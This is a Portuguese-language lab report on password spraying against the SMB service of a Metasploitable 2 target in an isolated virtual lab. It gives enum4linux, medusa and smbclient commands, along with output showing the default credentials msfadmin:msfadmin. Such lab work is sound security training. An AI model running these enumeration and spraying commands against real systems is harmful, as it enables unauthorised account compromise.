# 05 — Password Spraying em SMB

## 1. Objetivo

Realizar um teste de Password Spraying contra o serviço SMB do Metasploitable 2, utilizando o Medusa para verificar se alguma das contas identificadas durante a enumeração utiliza senhas conhecidas.

O laboratório foi executado em um ambiente virtual isolado, utilizando o Kali Linux como máquina de testes e o Metasploitable 2 como alvo.

## 2. Enumeração do serviço SMB

Inicialmente, foi utilizada a ferramenta `enum4linux` para coletar informações sobre o serviço SMB do alvo.

Comando utilizado:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

A enumeração identificou as seguintes informações:

| Informação | Resultado |
|---|---|
| Endereço IP | `192.168.56.101` |
| Hostname | `METASPLOITABLE` |
| Workgroup | `WORKGROUP` |
| Servidor | Samba 3.0.20-Debian |
| Sessão anônima | Permitida |

Também foi possível identificar diversas contas locais, incluindo:

- `user`
- `msfadmin`
- `service`
- `root`
- `www-data`
- `postgres`

A enumeração dos compartilhamentos identificou:

| Compartilhamento | Tipo | Resultado do mapeamento anônimo |
|---|---|---|
| print$ | Disk | Acesso negado |
| tmp | Disk | Mapeamento e listagem permitidos |
| opt | Disk | Acesso negado |
| IPC$ | IPC | Não aplicável |
| ADMIN$ | IPC | Acesso negado |

A descoberta de uma sessão anônima permitida e de um compartilhamento acessível sem autenticação demonstra uma exposição de informações e permissões que merecem atenção.

## 3. Preparação das listas

Com base nos usuários identificados durante a enumeração, foi criada uma lista contendo três contas para os testes:

```bash
printf "user\nmsfadmin\nservice\n" > smb_users.txt
```

Conteúdo de `smb_users.txt`:

```text
user
msfadmin
service
```

Foram utilizadas senhas de teste individualmente, mantendo a metodologia de Password Spraying: uma senha por execução, testada contra diferentes usuários.

## 4. Execução do Password Spraying

### 4.1. Primeiro teste

Inicialmente, foi utilizada a senha `password` contra as três contas selecionadas.

Comando:

```bash
medusa -h 192.168.56.101 -U smb_users.txt -p password -M smbnt -t 2
```

Resultado:

| Usuário | Senha | Resultado |
|---|---|---|
| user | password | Nenhuma autenticação válida identificada |
| msfadmin | password | Nenhuma autenticação válida identificada |
| service | password | Nenhuma autenticação válida identificada |

A execução foi concluída, mas não houve identificação de credenciais válidas.

### 4.2. Segundo teste

No segundo teste, foi utilizada a senha `msfadmin` contra os mesmos usuários.

Comando:

```bash
medusa -h 192.168.56.101 -U smb_users.txt -p msfadmin -M smbnt -t 2
```

Resultado identificado pelo Medusa:

```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

O resultado demonstrou que a combinação `msfadmin:msfadmin` foi aceita pelo serviço SMB. O Medusa também reportou acesso permitido ao recurso `ADMIN$` durante essa tentativa.

## 5. Validação manual

Para confirmar o resultado encontrado pelo Medusa, foi utilizado o cliente SMB `smbclient`.

Comando:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

Após informar a senha `msfadmin`, o servidor apresentou a lista de compartilhamentos disponíveis para o usuário autenticado:

```text
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk
IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin        Disk      Home Directories
```

A autenticação foi aceita, confirmando manualmente a validade das credenciais identificadas pelo Medusa. O comando também permitiu visualizar os compartilhamentos anunciados pelo servidor, sem realizar a abertura ou listagem do conteúdo de cada um deles.

## 6. Análise dos resultados

Os testes demonstraram que:

- A enumeração SMB permitiu identificar contas locais e compartilhamentos disponíveis.
- O servidor permitiu estabelecer uma sessão anônima, expondo informações sem autenticação.
- O compartilhamento `tmp` permitiu mapeamento e listagem anônimos.
- A senha `password` não resultou em autenticação válida para os três usuários testados.
- A senha `msfadmin` permitiu identificar a combinação válida `msfadmin:msfadmin`.
- O Medusa reportou acesso permitido ao recurso `ADMIN$` durante a autenticação identificada.
- A autenticação encontrada pelo Medusa foi confirmada manualmente com `smbclient`.

O uso de uma senha simples e igual ao nome da conta demonstra o risco de credenciais previsíveis e reutilizadas.

## 7. Evidências

- `06-smb-enumeration-target.png` — Identificação do servidor e verificação da sessão anônima.
- `07-smb-enumeration-users.png` — Usuários identificados durante a enumeração.
- `08-smb-enumeration-shares.png` — Compartilhamentos identificados e resultados dos testes de acesso anônimo.
- `09-smb-spraying.png` — Primeiro teste de Password Spraying utilizando a senha `password`.
- `10-smb-credential-found.png` — Identificação da combinação `msfadmin:msfadmin` pelo Medusa.
- `11-smb-manual-validation.png` — Validação manual da autenticação utilizando o `smbclient`.

## 8. Conclusão

O cenário de Password Spraying foi concluído com sucesso. A utilização do Medusa permitiu identificar uma combinação válida de usuário e senha no serviço SMB do Metasploitable 2.

A validação manual confirmou o resultado, demonstrando que as credenciais `msfadmin:msfadmin` permitem autenticação no serviço.

O laboratório também evidenciou riscos relacionados à exposição de informações por sessões anônimas, permissões em compartilhamentos e utilização de senhas fracas.